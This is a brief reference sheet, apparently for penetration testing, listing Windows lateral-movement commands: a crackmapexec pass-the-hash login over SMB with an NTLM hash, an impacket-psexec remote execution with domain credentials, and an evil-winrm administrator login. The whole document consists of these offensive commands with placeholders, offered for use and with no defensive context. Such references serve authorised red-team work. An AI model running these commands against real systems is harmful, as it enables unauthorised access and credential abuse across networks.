# Lateral Movement Reference
Tags: lateral movement, pass the hash, psexec, WinRM, crackmapexec, impacket

## Pass the Hash
- `crackmapexec smb <range> -u admin -H <ntlm_hash>`

## PsExec
- `impacket-psexec domain/user:pass@<target>`

## WinRM
- `evil-winrm -i <target> -u administrator -p password`
